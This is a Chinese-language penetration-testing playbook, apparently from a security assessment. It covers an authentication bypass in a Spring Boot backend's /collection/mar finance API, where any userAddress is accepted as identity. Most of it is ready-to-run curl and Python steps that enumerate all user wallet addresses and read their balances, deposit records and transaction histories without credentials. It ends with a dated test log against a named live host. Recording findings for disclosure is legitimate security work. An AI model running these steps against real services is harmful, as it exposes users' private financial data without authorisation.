# Spring Boot /collection/mar 财务接口零鉴权（userAddress 即身份）

## 适用面 / 前置条件

- 目标是 Spring Boot + Springfox 的 `/collection` 前缀后端，常见线索：
  - `GET /collection/v2/api-docs` 可未授权读取，且 `securityDefinitions` / `security` 为空；
  - 接口统一返回 `{"success":true,"code":200,"result":{...}}`。
- 财务接口以请求里的 `userAddress` 为唯一查询键，不校验 token / Cookie / Authorization，也不返回 401。
- 直连目标：`curl --noproxy '*'`（本地代理可能改回包，造成假阴性）。

## 0) 入口与鉴权模型确认

```bash
T='<TARGET>'
curl -sS --noproxy '*' "https://$T/collection/v2/api-docs" -o api-docs.json
python3 - <<'PY'
import json
d = json.load(open('api-docs.json'))
print('securityDefinitions:', d.get('securityDefinitions'))
print('security:', d.get('security'))
print('paths:', len(d.get('paths', {})))
for p in d.get('paths', {}):
    if any(k in p.lower() for k in ('wallet', 'deposit', 'transaction', 'invite', 'withdraw')):
        print(p, list(d['paths'][p].keys()))
PY
```

判据：`securityDefinitions` 为 null/空、`security` 为空 → 后端未声明鉴权方案。
注意：这只说明“没有全局鉴权声明”，仍需逐个接口实测。

## 1) 零参数拿全站真实地址

```bash
curl -sS --noproxy '*' "https://$T/collection/mar/invite/list"
```

判据：HTTP 200 + `result.total > 0` + `result.rows[].address` 为 0x 地址
（还可能带 `parentId` / `idPath` / `createTime` / `updateTime`）。
本例：`total=29`，首屏 10 条真实钱包地址。

## 2) 任意地址读余额

```bash
ADDR='0x...'   # 从第 1 步或链上公开数据取
curl -sS --noproxy '*' "https://$T/collection/mar/wallet/balance/getWallet/$ADDR"
```

判据：HTTP 200 + `result.walletAddress == ADDR` + `availableBalance` / `totalBalance` 为数值。
本例：`availableBalance=141.97…`、`totalBalance=315.97…`（金额随用户不同）。
负控：换一个不存在的地址 → 仍 200，只是余额 0，说明服务端没有会话 / 权限概念。

## 3) 充值记录

```bash
curl -sS --noproxy '*' "https://$T/collection/mar/deposit/record/list?userAddress=$ADDR"
```

判据：HTTP 200 + `result.total` + `rows[]` 含
`depositAmount`、`saicAmount`、`tokenSymbol`、`createTime`、`depositStatus`。
本例：1 条，`tokenSymbol=SAIT`，`saicAmount=315.97…`。

## 4) 资金流水

```bash
curl -sS --noproxy '*' "https://$T/collection/mar/transaction/list?userAddress=$ADDR"
```

判据：HTTP 200 + `rows[]` 含
`transactionNo`、`transactionType`、`transactionDesc`、`tokenSymbol`、`amount`、`direction`、`createTime`。
本例：12 条（REWARD / CONSUME 等）。

## 5) 同族只读接口扩展（按 api-docs 全量列出后逐个探）

```
/collection/mar/withdraw/record/list?userAddress=
/collection/mar/message/record/list?userAddress=
/collection/mar/rewards/transaction/list?userAddress=
/collection/mar/invite/record/list?userAddress=
/collection/mar/invite/chart?userAddress=
/collection/mar/invite/parent?userAddress=
/collection/mar/wallet/earning?userAddress=
/collection/mar/wallet/totalAssert?userAddress=
/collection/mar/charts/overview?userAddress=
```

- 有的接口**不需要参数**就返回全站聚合数据（如 invite/list）；有的必须带 userAddress。
- 只读优先；写接口（withdraw/apply、transfer 等）不要碰，除非有明确授权与零风险验证方案。

## 6) 批量 / 枚举边界

- 地址来自公开链上数据（同链、同代币持有者）或 invite/list，不需要爆破。
- 控制频率（≤2 req/s），避免把只读验证做成数据抓取；报告中只保留证明所需的少量样本。

## 判定与失败原因

阳性三要素：
1. 请求不带任何鉴权头；
2. HTTP 200 且 `success=true`；
3. 返回真实数值 / 记录，且与入参地址一致。

失败常见原因：
- 走本地代理 → 代理页 / 403 / 空包，必须 `--noproxy '*'`；
- 前缀不是 `/collection` → 从前端 bundle 或 api-docs 找网关前缀；
- 接口存在但参数名不是 `userAddress`（试 `address` / `walletAddress`，或直接看 api-docs 的 parameter 定义）；
- GET 返回 405 → 看 api-docs 的 method，可能要求 POST；
- 返回全 0 是正常新地址，换一个有流水的地址再判。

## 分级

High：任意人可枚举全站用户钱包地址并读取余额、充值、资金流水，属于未授权访问敏感财务数据。
若同组写接口也无鉴权，可升级为资金操作风险。

## 实测记录（脱敏）

- 2026-11-10 07:19–07:24 (UTC+8)，task#195 / finding#145，对 https://forge.ai-smart.io 零凭证 curl 直连：
  - `GET /collection/mar/invite/list` → 200，`total=29`，首屏 10 个真实 0x 地址；
  - `GET /collection/mar/wallet/balance/getWallet/0x693e…9519` → 200，available 141.97… / total 315.97…；
  - `GET /collection/mar/deposit/record/list?userAddress=0x693e…9519` → 200，1 条，SAIT 315.97…；
  - `GET /collection/mar/transaction/list?userAddress=0x693e…9519` → 200，12 条，含 transactionNo / amount / createTime。
- 全程无 Cookie / Authorization / token。
